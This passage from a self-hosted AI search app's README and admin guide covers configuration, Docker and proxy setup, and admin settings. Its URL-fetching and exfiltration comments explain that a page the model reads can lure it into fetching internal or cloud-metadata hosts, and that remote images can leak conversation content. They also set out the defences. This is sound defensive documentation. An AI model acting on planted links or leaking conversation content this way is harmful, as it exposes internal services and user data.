# SEARCH_MAJOR_ENGINES=duckduckgo,brave,startpage,mojeek,bing,google
# SEARCH_TIMEOUT_MS=20000                     # per-query timeout; on timeout the search yields no results
#                                              # instead of hanging the whole chat request

# ── spejaren (optional) ───────────────────────────────────────────────────────
# SPEJAREN_URL=http://spejaren:8000           # a spejaren small-web index; unset = not used
# SPEJAREN_API_KEY=                           # the API key configured on the spejaren side
# SPEJAREN_COUNT=4                            # hits spejaren adds to each web search, on top of SearXNG's
# SPEJAREN_TIMEOUT_MS=3000                    # per request; on timeout spejaren contributes nothing
# SPEJAREN_TRUSTED=false                      # true = searchable from locked spaces (see Locked spaces)

# Query reformulation runs on the critical path of every balanced/thorough request, before any
# output reaches the browser, so it is bounded like every other network call here. On timeout
# the request proceeds without pre-search rather than hanging.
# REFORMULATE_TIMEOUT_MS=8000

# How similar two search queries must be (Jaccard overlap of content words, 0–1) before the
# second is treated as a repeat and skipped. Raise towards 1.0 to suppress less; lower it if the
# model still wastes its limited tool rounds re-asking the same thing in different words.
# QUERY_DUPLICATE_THRESHOLD=0.8

# ── URL fetching ──────────────────────────────────────────────────────────────
# Pasted URLs are prefetched before the model runs; the model can also fetch URLs
# itself via the fetch_url tool. Both paths share the limits below — see the "URL
# fetching" section of the user guide for how they interact.
# By default requests come from the server's IP. Set FETCH_PROXY_URL to route
# them through an HTTP or SOCKS5 proxy (e.g. Tor, Privoxy).
# FETCH_PROXY_URL=socks5://127.0.0.1:9050    # optional proxy for URL fetches
# FETCH_MAX_CHARS=100000                      # raw per-fetch scrape/cache ceiling (one page's extracted text, default: 100000).
#                                              # Does NOT bound what reaches the model — see FETCH_MAX_URL_CONTEXT_CHARS and
#                                              # CONTEXT_TOKEN_LIMIT below. Safe to raise independently for scraping/caching.
#                                              # Must stay >= FETCH_MAX_URL_CONTEXT_CHARS or a startup warning is logged.
# FETCH_MAX_PAGES=8                           # max pages fetched via ?page=N pagination (prefetch path only; default: 8)
# FETCH_MAX_URL_CONTEXT_CHARS=40000           # default per-URL ceiling on content injected into the model's context (overridable in
#                                              # Admin → Settings, capped there at FETCH_MAX_CHARS) — applies to
#                                              # both pasted URLs and the fetch_url tool (default: 40000)
# FETCH_SUMMARIZE_MAX_CHUNKS=6               # max chunks when summarising oversized URL content (default: 6)
# URL fetching refuses loopback, private (RFC1918/CGNAT), link-local (incl. the
# 169.254.169.254 cloud-metadata address) and non-http(s) targets — on the original URL and
# on every redirect hop. The model can be talked into fetching a URL by a page it reads, so
# without this a planted link would reach your Ollama/SearXNG/LiteLLM instances.
# FETCH_ALLOW_PRIVATE_HOSTS=true              # only if you deliberately fetch internal pages (e.g. an intranet wiki)
# FETCH_TIMEOUT_MS=10000                      # per attempt (static, then Playwright), so an unreachable
#                                              # page costs at most ~2× this before the model is told
# STREAM_RESUME_GRACE_MS=90000                # how long a generation keeps running after the client's
#                                              # connection drops, waiting for it to reconnect

# ── Server ────────────────────────────────────────────────────────────────────
PORT=3000                                   # not used in Docker (see docker/compose.yml)
DB_PATH=queriocity.db                       # path to SQLite database file (for docker see docker/compose.yml))
JWT_SECRET=change-me-in-production-32chars!!
# ALLOWED_ORIGIN=https://queriocity.example # CORS. Unset = same-origin only (correct for normal
#                                            # deployments — the client is served from this same
#                                            # origin). Set only for a separate front end elsewhere.
# COOKIE_SECURE=false                        # set false ONLY for local http dev; otherwise the
#                                            # session cookie is marked Secure and a browser will
#                                            # refuse to store it over plain http
# TRUST_PROXY=true                           # set when behind nginx/Caddy so login rate limits key
#                                            # on the real client address instead of the proxy's.
#                                            # Do NOT set when exposed directly — the header is
#                                            # then client-forgeable.

# ── Exfiltration controls (see "Preventing data exfiltration") ───────────────
# CONTENT_SECURITY_POLICY=                   # replaces the app's default policy wholesale; `off`
#                                            # disables it. The default stops the browser loading
#                                            # remote images out of an answer, which is otherwise a
#                                            # silent way for conversation content to leave.
# EGRESS_GUARD=enforce                       # screening of fetch_url URLs and web_search queries:
#                                            # enforce | log (score and log only) | off
# EGRESS_APPROVAL_TIMEOUT_MS=60000           # how long an approval prompt waits before refusing

# ── Rate limits (per user, per minute; 0 disables one) ───────────────────────
# RATE_LIMIT_CHAT_PER_MIN=30
# RATE_LIMIT_SUGGEST_PER_MIN=60
# RATE_LIMIT_INGEST_PER_MIN=10

# ── Logging ──────────────────────────────────────────────────────────────────
# LOG_LEVEL=info                             # debug | info | warn | error. info: requests, each
#                                            # turn's summary, jobs, admin actions; debug adds the
#                                            # per-step trace (searches, fetches, rewrites)

# ── Embedding reset ──────────────────────────────────────────────────────────
# ALLOW_EMBED_RESET is obsolete and no longer read. Changing EMBED_DIMENSIONS
# now rebuilds the vector tables and re-embeds from the stored chunk text at the
# next start; nothing is deleted, so there is nothing left to gate.

# ── Reformulate context limits ────────────────────────────────────────────────
# The small model receives recent conversation history so it can resolve
# pronouns and follow-up references ("it", "that company", etc.) when
# rewriting queries. These caps bound how much history is injected, keeping
# the small model's context short for latency. (CHARS_PER_TOKEN chars ≈ 1 token, default 4)
REFORMULATE_USER_CTX=400                  # max chars of prior user turns
REFORMULATE_ASSISTANT_CTX=1000            # max chars of prior assistant turns

# ── Chat context window ───────────────────────────────────────────────────────
# Context window of the main chat/thinking model in tokens. Used for three things:
#  - a fixed floor (TOOL_BUDGET_RESERVE_FRACTION, default 30%) of the input budget is
#    reserved for the fetch_url/web_search tools BEFORE history trimming runs, so a
#    long conversation can never leave the agentic loop with no room left to search/fetch;
#  - conversation history is trimmed (or, if "Compress dropped history" is enabled in
#    Admin → System settings, summarized by the small model and folded into the system
#    prompt instead of discarded; the summary is stored per chat and extended turn by
#    turn) to fit what's left of the budget after that floor is
#    set aside;
#  - the per-URL context cap for pasted URLs is derived from what's left of the 80%
#    budget after the system prompt and history (see FETCH_MAX_URL_CONTEXT_CHARS);
#  - a cumulative per-turn budget for the fetch_url/web_search tools: every call
#    the model makes during one research turn draws from this same shared pool,
#    and once it's nearly spent, further calls are refused so the prompt can't
#    grow past the model's real context window — regardless of how many
#    searches/fetches the model attempts or how high FETCH_MAX_CHARS is set.
# Applies to the env models only; a model from Admin → Models has its own Context tokens.
# ⚠ Default is 8192 — set to your actual model context or history will be
# over-trimmed. (Converted to characters with CHARS_PER_TOKEN, default 4.)
# CONTEXT_TOKEN_LIMIT=32768               # ⚠ default: 8192 (too small for most modern models)

# Fraction of the input budget (CONTEXT_TOKEN_LIMIT × 0.8) reserved for agentic tool
# (web_search/fetch_url) results during balanced/thorough research turns, held back from
# conversation-history trimming so a long chat can never starve the tools of room to work.
# Default 0.3 (30% reserved for tools; history gets the remaining 70% before trimming kicks in).
# TOOL_BUDGET_RESERVE_FRACTION=0.3

# Context window of the small utility model, in tokens. Used to derive a safe per-call input
# chunk size for query reformulation, URL summarisation, query suggestions, and — as of the
# history-compression feature above — chunking dropped conversation history before it's
# summarized. This is a client-side accounting number only: it is never sent to the small-model
# server, so it must match what that server is actually configured with (e.g. Ollama's num_ctx,
# llama.cpp's --ctx-size) or these calls can themselves overflow the small model's real context.
# ⚠ Default is 4096 — set this to your actual small model's context, not the main model's.
# SMALL_MODEL_CONTEXT_TOKENS=4096

# Characters per token, the single conversion behind every context budget in the app: the chat
# model's history/tool budget, the small model's input cap, and embedding batch sizes all derive
# from it. 4 is the ordinary figure for English prose under a BPE tokenizer. Dense technical text,
# code and non-English tokenize worse (nearer 3) — lower this if a server starts rejecting requests
# as over-context. It multiplies with the reserve fractions already applied to each budget, so small
# changes here move every limit at once.
# CHARS_PER_TOKEN=4

# Max output tokens for flash mode responses. Default 400 (intentionally terse, but with
# headroom for the "at most 5 sentences" the flash prompt asks for — plus the reasoning
# tokens a thinking-capable model spends before it writes. At 200 dense answers were cut
# off mid-sentence).
# FLASH_MAX_TOKENS=400

# Max output tokens for balanced/thorough research, the writer, and synthesis
# fallbacks. Backstop against runaway generation (especially thinking-model
# reasoning loops); covers reasoning + answer tokens together. For a clean stop
# on a thinking model, also bound reasoning server-side (e.g. llama.cpp
# --reasoning-budget) so the cap isn't spent entirely on <think> tokens. Default 6000; Admin → Context
# → Answer length cap overrides it.
# RESEARCH_MAX_TOKENS=6000
```

## Running

**Development** (hot-reload server + Vite dev server):

```bash
bun run dev           # server only (port 3000)
bun run dev:client    # Vite client (port 5173, proxies /api → 3000)
# or both at once:
bun run start
```

**Production**:

```bash
bun run build:client  # compile React app into dist/client/
bun run serve         # serve API + static files on a single port
```

Open `http://localhost:3000`. The first user to register becomes an admin.

---

## Docker

### Build

```bash
docker compose -f docker/compose.yml build
```

### Configure

Copy `docker/env.template` to `docker/env.local` and fill in your values:

```bash
cp docker/env.template docker/env.local
# edit docker/env.local
```

Key differences from the bare-metal config:

- `DB_PATH=/data/queriocity.db` — the container writes the database to `/data`; mount a host directory there for persistence.
- If your LLM servers (Ollama, llama.cpp, SearXNG, etc.) run on the **host machine**, replace `localhost` with `host.docker.internal` in all `*_BASE_URL` and `SEARXNG_URL` values.
- `PORT` is not used in Docker — the container always listens on port 3000 internally. The external port is set in `docker/compose.yml` (`"8012:3000"` by default).

`docker/env.local` is excluded from the Docker image via `.dockerignore`.

### Run

```bash
docker compose -f docker/compose.yml up -d
```

The app is available at `http://localhost:8012` (or whatever external port is set in `compose.yml`).

The database is stored in `docker/data/queriocity.db` on the host — a plain file you can
inspect, back up, or copy directly. The `docker/data/` directory is excluded from git, so
create it before the first run:

```bash
mkdir -p docker/data
```

To stop without losing data:

```bash
docker compose -f docker/compose.yml down
```

If you prefer a Docker-managed volume instead, replace the `volumes:` block in `compose.yml`:

```yaml
# replace this:
    volumes:
      - ./data:/data

# with this:
    volumes:
      - queriocity-data:/data

volumes:
  queriocity-data:
```

The data will then live under `/var/lib/docker/volumes/docker_queriocity-data/` and is
managed by Docker rather than appearing as a regular directory.

`extra_hosts: host.docker.internal:host-gateway` is set in the compose file and is required
on Linux to make `host.docker.internal` resolve to the host. Docker Desktop on macOS/Windows
adds this automatically.

`user: "${UID:-1000}:${GID:-1000}"` runs the container process as your host user's UID/GID
(defaulting to 1000:1000). This ensures files written to the `./data` volume are owned by
your user rather than root, so you can read, copy, and back up the database without `sudo`.

The schema is created automatically on first start — no separate migration step needed.

### Reverse proxy

Queriocity does not terminate TLS itself — put a reverse proxy in front of it. Where the
proxy runs decides how the app should be published, and getting this wrong produces a
**502 Bad Gateway** even though the app is running perfectly.

`compose.yml` publishes `8012:3000` (all interfaces) by default, which works in every case.

**If the proxy runs on the host** (nginx or Caddy installed on the machine itself), tighten
the mapping so port 8012 is not reachable from the LAN:

```yaml
    ports:
      - "127.0.0.1:8012:3000"
```

**If the proxy runs in a container** (Nginx Proxy Manager, Traefik, a dockerised nginx),
do *not* use the loopback mapping: inside that container `127.0.0.1` is the container
itself, not your host, so it cannot reach a loopback-published port — that is the 502.
Either keep the default `8012:3000` and point the proxy at the host's LAN address, or
better, drop the published port entirely and let the two containers talk directly:

```yaml
services:
  queriocity:
    # ports:                       ← remove; nothing needs to be published
    networks: [default, npm_default]

networks:
  npm_default:
    external: true                 # the network your proxy already runs on
```

Then set the proxy's forward target to the container name and its internal port —
`docker-queriocity-1` / `3000` — instead of a host address. Nothing is exposed on the LAN
at all, and traffic no longer round-trips through the host.

Check the network name with `docker inspect <proxy-container> --format '{{range $k,$v := .NetworkSettings.Networks}}{{$k}}{{end}}'`.

#### nginx configuration

The settings below matter regardless of where nginx runs; set `proxy_pass` to whichever
target applies from the section above. In Nginx Proxy Manager, the streaming and timeout
directives go in the proxy host's **Advanced** tab, and "Websockets Support" should be on.

Streaming should work without any of this: every SSE response carries `X-Accel-Buffering: no`,
which disables nginx buffering for that response alone. Set the directives below anyway if your
proxy is not nginx-based, or if answers still arrive in bursts rather than word by word — that
symptom, and progress messages never appearing under the chat, both mean the stream is being
held somewhere in front of the app.

```nginx
server {
    listen 443 ssl http2;
    server_name queriocity.example;

    ssl_certificate     /etc/letsencrypt/live/queriocity.example/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/queriocity.example/privkey.pem;

    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;

    # Matches the 50 MB upload limit; without it nginx rejects large files with 413.
    client_max_body_size 50m;

    location / {
        # Host-installed nginx. From a containerised proxy use the host's LAN address, or
        # http://docker-queriocity-1:3000 on a shared Docker network — never 127.0.0.1.
        proxy_pass http://127.0.0.1:8012;
        proxy_http_version 1.1;

        proxy_set_header Host              $host;
        proxy_set_header X-Real-IP         $remote_addr;
        proxy_set_header X-Forwarded-For   $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;

        # Belt-and-braces for streamed answers. The app already sends
        # `X-Accel-Buffering: no` on its SSE responses, which nginx honours on its own, so
        # this is here for proxies that ignore that header. With buffering on and the header
        # ignored, progress messages never appear and the answer lands in bursts.
        proxy_buffering off;
        proxy_cache off;
        proxy_read_timeout 600s;
    }
}

server {
    listen 80;
    server_name queriocity.example;
    return 301 https://$host$request_uri;
}
```

Set `TRUST_PROXY=true` in `env.local` to go with `X-Forwarded-For` above — otherwise every
user shares one login rate-limit bucket keyed on the proxy's own address. Nginx Proxy Manager
sets that header itself, so the same applies there. Leave `COOKIE_SECURE` unset (it defaults
to on) and `ALLOWED_ORIGIN` unset (same-origin only).

**A Content-Security-Policy is set by the app itself**, so it applies whether or not you run a
proxy — see [Preventing data exfiltration](#preventing-data-exfiltration) for what it is for. Do
not add one here as well: two `Content-Security-Policy` headers are intersected by the browser, so
a proxy-level copy can only break things the app already allows. Override it with the
`CONTENT_SECURITY_POLICY` env var instead.

**Hard requirements**, which the app assumes rather than checks:

- **One instance.** Rate limits and running chats live in the process's memory, so two
  instances behind one proxy each allow the full limit and cannot stop each other's runs.
- **Reachable only through the proxy** when `TRUST_PROXY=true`. The app then believes the last
  `X-Forwarded-For` hop, which anyone reaching the port directly can set to dodge login limits.
- **HSTS comes from the proxy** (the `Strict-Transport-Security` line above). The app does not
  send it, so serving the app's own port to browsers without a proxy leaves that out.

---

## Example deployment

Queriocity needs three external services: a **web search backend** (SearXNG), and one or more **model servers** (an openai compatible such as llama.cpp or ollama for local use).

A practical setup could be using a **proxy layer** (e.g. LiteLLM) to give all your models a single unified endpoint while having multiple loaded models using their own separate model servers. This guide walks through an example self-hosted stack on Linux using Docker for SearXNG and LiteLLM, and bare-metal llama.cpp for the models.

### 1. SearXNG

The only required change from the default SearXNG config is to enable JSON output, which Queriocity's search calls depend on.

Create a `settings.yml` with at minimum:

```yaml
search:
  formats:
    - html
    - json
```

Run with Docker:

```bash
docker run -d \
  --name searxng \
  -p 4000:8080 \
  -v $(pwd)/searxng:/etc/searxng \
  searxng/searxng
```

Set `SEARXNG_URL=http://localhost:4000` in your Queriocity env. If Queriocity runs in Docker too, use `http://host.docker.internal:4000`.

### 2. llama.cpp model servers

Run a `llama-server` in OpenAI-compatible mode for each model. Each model needs its own port. All models need to fit in vram simultaneously for this example setup.

```bash
# Large instruct model (main chat + researcher)
# Add --mmproj /models/my-instruct-mmproj.gguf to enable vision (image attachments).
# The mmproj file is a separate download alongside the main model weights.
# Also add --image-min-tokens 1024 for Qwen-VL models (improves grounding accuracy).
# In LiteLLM, set supports_vision: true on this model entry.
llama-server \
  --model /models/my-instruct-model.gguf \
  --alias my-chat-model \
  --host 0.0.0.0 --port 8095 \
  --ctx-size 65536 \
  --n-gpu-layers 99 \
  --threads 8

# Small/fast model (query reformulation)
llama-server \
  --model /models/my-small-model.gguf \
  --alias my-small-model \
  --host 0.0.0.0 --port 8093 \
  --ctx-size 4096 \
  --n-gpu-layers 99 \
  --threads 4

# Embedding model
llama-server \
  --model /models/my-embed-model.gguf \
  --alias my-embed-model \
  --host 0.0.0.0 --port 8096 \
  --ctx-size 32768 \
  --n-gpu-layers 99 \
  --embedding
```

**Hybrid thinking models** (e.g. Qwen3.5): You can set it up so that llama.cpp exposes a single server for both thinking and non-thinking variants where you instead control which mode to use via `enable_thinking` in the LiteLLM config (see below) — no separate server flag is needed.

### 3. LiteLLM proxy

LiteLLM maps friendly model names to your llama.cpp backends and exposes a single OpenAI-compatible endpoint. This lets Queriocity use one `BASE_URL` for all models.

**`litellm_config.yaml`**:

```yaml
model_list:
  - model_name: my-chat-model
    litellm_params:
      model: openai/my-chat-model
      api_base: http://host.docker.internal:8095/v1
      api_key: none

  # For hybrid thinking models: two entries pointing at the same server,
  # one with thinking enabled and one without.
  - model_name: my-think-model
    litellm_params:
      model: openai/my-chat-model
      api_base: http://host.docker.internal:8095/v1
      api_key: none
      extra_body:
        chat_template_kwargs:
          enable_thinking: true

  - model_name: my-small-model
    litellm_params:
      model: openai/my-small-model
      api_base: http://host.docker.internal:8093/v1
      api_key: none

  - model_name: my-embed-model
    litellm_params:
      model: openai/my-embed-model
      api_base: http://host.docker.internal:8096/v1
      api_key: none
      mode: embedding
      custom_llm_provider: openai
```

Run LiteLLM via Docker:

```yaml
# docker-compose.yml
services:
  litellm:
    image: docker.litellm.ai/berriai/litellm:main-stable
    ports:
      - "8000:4000"
    volumes:
      - ./litellm_config.yaml:/app/config.yaml
    command: --config /app/config.yaml
    extra_hosts:
      - "host.docker.internal:host-gateway"   # required on Linux
```

```bash
docker compose up -d
```

### 4. Queriocity env

With LiteLLM running on port 8000, configure Queriocity using `BASE_URL` so all models route through it:

```dotenv
BASE_URL=http://localhost:8000/v1    # or host.docker.internal:8000/v1 if in Docker
BASE_PROVIDER=openai

CHAT_MODEL=my-chat-model
SMALL_MODEL=my-small-model
EMBED_MODEL=my-embed-model
EMBED_DIMENSIONS=1536               # match your embedding model's output size
EMBED_CONTEXT_TOKENS=4096           # match the context your embedding server was started with

# Optional: dedicated thinking model for thorough mode researcher phase
THINKING_MODEL=my-think-model

SEARXNG_URL=http://localhost:4000

JWT_SECRET=                         # generate with: openssl rand -base64 32
DB_PATH=./queriocity.db
```

See the [Environment variables](#environment-variables) section for the full reference.

> **Note:** Some tuning parameters (attachment character limit, reranker top-N, memory budget, dream compaction settings) are configurable at runtime in **Admin > System settings** without restarting the server.

### Reranker (optional)

llama.cpp supports reranking via the `--reranking` flag. Run a cross-encoder model on its own port:

```bash
llama-server \
  --model /models/my-reranker-model.gguf \
  --alias my-reranker-model
  --host 0.0.0.0 --port 8097 \
  --n-gpu-layers 99 \
  --reranking
```

Add the model to your LiteLLM config:

```yaml
  - model_name: my-reranker-model
    litellm_params:
      model: hosted_vllm/my-reranker-model   # hosted_vllm is a LiteLLM workaround; backend is llama.cpp
      api_base: http://host.docker.internal:8097
      api_key: none
      mode: rerank
```

Then set in your Queriocity env:

```dotenv
RERANK_BASE_URL=http://localhost:8000/v1   # via LiteLLM
RERANK_MODEL=my-reranker-model
```

Rerankers that return probabilities and ones that return raw logits (e.g. BGE reranker v2 on
llama.cpp) both work: logits are detected and normalised to 0–1, so the relevance thresholds in
Admin → Settings mean the same either way. To see where your reranker puts related and unrelated
resources, use **Admin → Similarity**.

---

# Admin guide

## User management

- Registration requires an **invite link** generated by an admin in the Admin panel > Users tab.
- Invites can optionally be scoped to a specific email address and expire after 7 days.
- Outstanding invites are listed under the generator with their status (pending / used /
  expired) and can be **revoked** — revoking deletes the token, so the link stops working
  immediately.
- Admins can view all users and manage roles.
- Deleting a user or changing their role **takes effect on their next request** — any session
  they already have open is invalidated rather than staying valid until the cookie expires.
- **Reset password** replaces a locked-out user's password with a generated temporary one,
  shown once in the panel. Pass it on securely: it is not stored in recoverable form and
  cannot be displayed again. The user's existing sessions are signed out immediately, and
  after logging in they see a banner prompting them to set their own password.
- Users change their own password under **Settings > Password**. Doing so signs out their
  other devices while keeping the current one active.

---

## System settings

The **Admin panel > System settings** tab exposes runtime-configurable parameters without requiring a server restart. Changes take effect immediately.

| Section | Setting | Default | Description |
|---|---|---|---|
| Memory | Token budget | 1000 | Max tokens of space memory injected into each request. Memories are chosen by relevance to the query, so this caps how many appear at once, not how many a space may hold |
| Memory | User memory budget | 300 | Max tokens of *About you* memory injected into every chat, space or not. Only applies to users who enabled the setting; 0 disables it globally |
| Memory | RAG budget | 500 | Additional tokens reserved for RAG results (chat history + tagged files); 0 disables RAG. Also bounds a [collection](#collections) block, which is budgeted separately, so a request with collections ticked may spend it twice |
| Memory | Dream hour | Disabled | Server hour (0–23) to run nightly compaction, or disabled |
| Memory | Dream threshold | 1500 | Compaction triggers when space memory exceeds this many tokens |
| Memory | Dream target | 700 | Token target after compaction |
| Memory | Dream deep | Off | Re-extract memories from source conversations using the thinking model during the dream pass |
| Memory | Extraction context | 6000 | Max characters of conversation fed to the small model when extracting memories. Clamped to what the small model's context allows — a larger value has no effect, and the panel says so |
| Retrieval | Chunks per search | 15 | How many nearest chunks each vector search retrieves — document RAG, chat-history RAG, and the `uploads_search` / `search_space_history` tools. One value for all of them. Reranking prunes this list, so it is also the ceiling on what reranking can consider |
| Reranking | Top N | 15 | Results kept after reranking (requires `RERANK_MODEL`). Applies to pre-search results in balanced and thorough, and to the accumulated sources handed to the thorough writer — lower it to shrink prompts, raise it to give the model more to work with |
| Search | Query reformulation | On | Use a small LLM to rewrite queries before searching. Improves relevance at the cost of a small model call. Disable on slow hardware. |
| Search | Chat titles by the small model | On | A new chat is titled from its first question, prefixed with the document, collection or recipe it reads. When that title is cut short or under three words, the small model names the chat from the first exchange, after the answer is shown; a title you renamed is never replaced. |
| Search | Max pages per URL | 8 | How many paginated pages to fetch when a user provides a URL (`?page=2`, `?page=3`…). 0 = unlimited. |
| Search | Summarize oversized URL content | Off | Summarize fetched URL content that exceeds the context budget with the small model instead of hard-truncating. Adds latency. |
| Retrieval | Notes-first budget | 1500 | Tokens of your own notes (plus the opening of the notes they link with) injected when a question is sent with **Notes first**. |
| Context use | RSS feeds per monitor run | 50%, ceiling 50000 | News content fetched per monitor run when RSS sources are selected. Items per feed and content length per item scale automatically to fill it. |
| Context use | Each attached file | 50%, ceiling 20000 | The ceiling is applied when a file is attached, the share when the message is sent, since the model can still be changed in between; the message box warns about both, and the stored message keeps everything up to the ceiling. The *query* embedding for that turn uses only the first `EMBED_MAX_INPUT_CHARS` — a startup warning appears if you set the ceiling much higher. Never above 500,000. |
| Context use | Each web page | 25%, ceiling 40000 | Pasted or fetched by the model; see [per-URL context cap](#url-fetching). |
| Context use | Whole collection: full text up to | 30000 / 1000000 tokens | Ceilings for local and cloud models; the model's own context always caps both. |
| Context use | Compress dropped history | Off | When a research turn's conversation history must be trimmed to fit the context budget, summarize the dropped messages with the small model instead of discarding them, folded into the system prompt. Adds latency; only applies to balanced/thorough turns. |
| Resources | Minimum similarity for "Similar content" | 0.5 | Cosine similarity another resource must reach to be suggested as similar, when no reranker judges the candidates. Model-dependent; calibrate from the `[related] similarities` log line. 0 shows the nearest regardless. |
| Resources | Minimum reranker relevance for "Similar content" | 0.5 | With `RERANK_MODEL` set, the reranker relevance (0–1) a candidate must reach. Calibrate from the `[reranker]` log lines. |
| Resources | Topic map similarity | 0.6 | Average cosine similarity at which Explore → Topics stops merging notes into a topic. Higher: more, tighter topics. Depends on the embedding model; the Cosine column in Admin → Similarity shows what your related and unrelated notes score. |
| Resources | Tag match similarity | 0.8 | Cosine similarity at which a suggested topic is offered as an existing tag, and at which Tidy tags hints two tags may be the same. Depends on the embedding model; calibrate from the `[tags] topic …` log lines, which give each topic's nearest tag and score. |
| Resources | Tag placement similarity | 0.6 | Lower cosine similarity at which a new topic is suggested beside its nearest tag in the tree (`tulips` near `plants/roses` → `plants/tulips`). Keep it below the match similarity. |
| Resources | Summarize on ingest | On | Generate a one-line summary and a few topics for every uploaded file, ingested URL and note, shown in the Resources list and detail view. One small-model call per resource, made after it is stored — a failure leaves it without a summary rather than losing it |

*Context use* limits are a **share** of what the running model can read (80% of its context size) and an optional **ceiling** in characters; whichever is smaller applies, and an empty ceiling means none. They follow the model, so nothing needs retuning when it changes; the ceiling is there for cost and for how long a local model reads. A table under the settings shows what they come to for each model.

The **RAG context budget** field also has a **Re-index chats** button that queues a background
re-index of all chat sessions across all users — useful after changing embedding models or
dimensions, and the way to clear duplicate chunks left by regenerating answers on an older version.

The **Users** tab lets admins manage accounts, roles, and invite links.

---

## Importing from Claude AI

If you have a Claude AI data export you can import your projects and conversation history into Queriocity using the bundled script. Projects are imported as spaces; conversations are imported as unassigned chat sessions (assign them to spaces via the UI afterwards).

**Note:** The Claude AI export format does not include the project↔conversation mapping, so all chats land as unassigned regardless of which project they belonged to in Claude. Conversations with no message text are skipped automatically, and blank titles are generated from the first message.

```bash
# Preview counts without writing anything
DB_PATH=docker/data/queriocity.db bun run scripts/import-claude.ts \
  --data-dir /path/to/claude-export --dry-run

# Run the import
DB_PATH=docker/data/queriocity.db bun run scripts/import-claude.ts \
  --data-dir /path/to/claude-export
```

The script prompts you to select a user when multiple accounts exist in the database. Re-running is safe — all inserts use `INSERT OR IGNORE` on the primary key.

---

## Backup

All persistent data lives in a single SQLite file. (For a user's own copy of their notes in a
portable format, see **Settings → Export**, which downloads an Obsidian vault — not a backup of the
app.) Use SQLite's `.backup` command to take a live snapshot without stopping the server:

```bash
sqlite3 /path/to/queriocity.db ".backup /path/to/backup/queriocity-$(date +%Y%m%d).db"
```

This is safe to run against a live database. To install a daily backup, drop this
script at `/etc/cron.daily/queriocity-backup`:

```bash
#!/bin/bash
sqlite3 /home/user/queriocity/docker/data/queriocity.db \
  ".backup /home/user/backups/queriocity-$(date +%Y%m%d).db"
find /home/user/backups -name "queriocity-*.db" -mtime +30 -delete
```

```bash
sudo install -m 755 queriocity-backup /etc/cron.daily/queriocity-backup
mkdir -p /home/user/backups
sudo run-parts --test /etc/cron.daily          # confirm it is picked up
sudo run-parts --report /etc/cron.daily        # run once now to verify output
```

The filename must have **no extension** (`run-parts` skips names with dots), and
the file must be executable. `cron.daily` scripts are run by `run-parts` from
`/etc/crontab` (or anacron), so this job will *not* appear in `crontab -l`; edit
the file directly to change it. Last-run state is tracked in
`/var/spool/anacron/cron.daily`.

If you use image generation, also back up the `images/` directory alongside the database file.

---

## Architecture overview

```
Browser (React + Vite)
        │  SSE stream
        ▼
Hono server (Bun)
  ├── /api/auth      — register, login (JWT + bcrypt)
  ├── /api/chat      — reformulate → pre-search → researcher → [writer]
  │                    (+ /suggest, /related, /resume/:id, /:id/stop)
  ├── /api/files     — upload/extract/list/delete, notes, tags, links, similar content,
  │                    graphs, topic map, link suggestions, splitting, Obsidian export
  ├── /api/history   — chat sessions + messages (pins, turn deletion) + memory lifecycle
  ├── /api/spaces    — spaces, per-space memories, compact, recreate
  ├── /api/admin     — user/invite management, system settings, model test
  ├── /api/templates  — custom prompt templates (CRUD, per-user)
  ├── /api/monitors   — monitors (CRUD, run, subscribe, global)
  ├── /api/feeds      — RSS feed catalog (served from news_feeds.json)
  ├── /api/users      — user settings, per-user memories (CRUD, suggest)
  └── /images/…       — generated images (per-user, auth-gated)
        │
        ├── SearXNG   (meta-search)
        ├── RSS feeds (fetched at monitor run time from news_feeds.json)
        ├── URL fetcher  (static + Playwright; optional proxy via FETCH_PROXY_URL)
        ├── Ollama / OpenAI-compatible API
        ├── Diffusion server (optional, image generation/editing)
        ├── Reranker API (optional, cross-encoder)
        └── SQLite + sqlite-vec   (queriocity.db)
             ├── chat sessions & messages
             ├── space memories (extracted, manual, compacted)
             ├── chat message chunks + embeddings  (space RAG)
             ├── uploaded file chunks + embeddings (library + space file RAG)
             ├── notes, tags, resource_links, link_dismissals, topic_names (linked notes)
             ├── custom_templates (per-user prompt templates)
             ├── monitors + monitor_subscriptions + monitor_runs
             └── app_settings (runtime-configurable parameters)
```

---

## Dependencies and licenses

All direct runtime dependencies use **MIT** or **Apache 2.0** licenses.

| Package               | License    | Purpose                               |
| -----------------------| ------------| ---------------------------------------|
| `hono`                | MIT        | HTTP server framework                 |
| `@hono/zod-validator` | MIT        | Request validation middleware         |
| `ai` (Vercel AI SDK)  | Apache 2.0 | LLM streaming & tool-call abstraction |
| `@ai-sdk/openai`      | Apache 2.0 | OpenAI-compatible provider adapter    |
| `zod`                 | MIT        | Schema validation                     |
| `jose`                | MIT        | JWT signing & verification            |
| `bcryptjs`            | MIT        | Password hashing                      |
| `drizzle-orm`         | Apache 2.0 | Type-safe SQLite ORM                  |
| `sqlite-vec`          | MIT        | Vector similarity search in SQLite    |
| `playwright`          | Apache 2.0 | Headless browser for JS-rendered pages |
| `youtube-transcript`  | MIT        | YouTube video transcript fetching     |
| `pdf-parse`           | MIT        | PDF text extraction                   |
| `tesseract.js`        | Apache 2.0 | OCR for image attachments             |
| `react` / `react-dom` | MIT        | UI framework                          |
| `react-markdown`      | MIT        | Markdown rendering                    |
| `lucide-react`        | ISC        | Icon library                          |

Dev dependencies (`vite`, `tailwindcss`, `@vitejs/plugin-react`, Babel
plugins, type stubs) are likewise MIT or Apache 2.0.

This project is licensed under **MIT**. It is compatible with all dependencies listed
above: MIT packages impose no downstream restrictions, and Apache 2.0 packages may be
included in MIT-licensed projects provided their copyright and license notices are
retained (which standard `node_modules` handling already does).

---

## AI transparency (EU AI Act Article 50)

Queriocity is an AI system that talks to users directly and generates synthetic images and text, so
[Article 50](https://artificialintelligenceact.eu/article/50/) of the EU AI Act applies to it. Its
transparency obligations have applied since **2 August 2026**, with marking of generated content
required on pre-existing systems from **2 December 2026**.

Being open source does not exempt it. Article 2(12) exempts free-and-open-source AI systems from
the Regulation *except* those falling under Articles 5 and 50 — which is precisely why that carve-out
exists.

### Two roles: provider and deployer

Article 50 splits its duties between two roles, and the split decides which of them is the software's
job and which is yours.

A **provider** (Art 3(3)) develops an AI system and places it on the market under its own name,
whether for payment or free of charge. Whoever publishes Queriocity is a provider. A **deployer**
(Art 3(4)) uses an AI system under their own authority — *except* where the use is "in the course of
a personal non-professional activity". Running an instance for yourself, your family or your friends
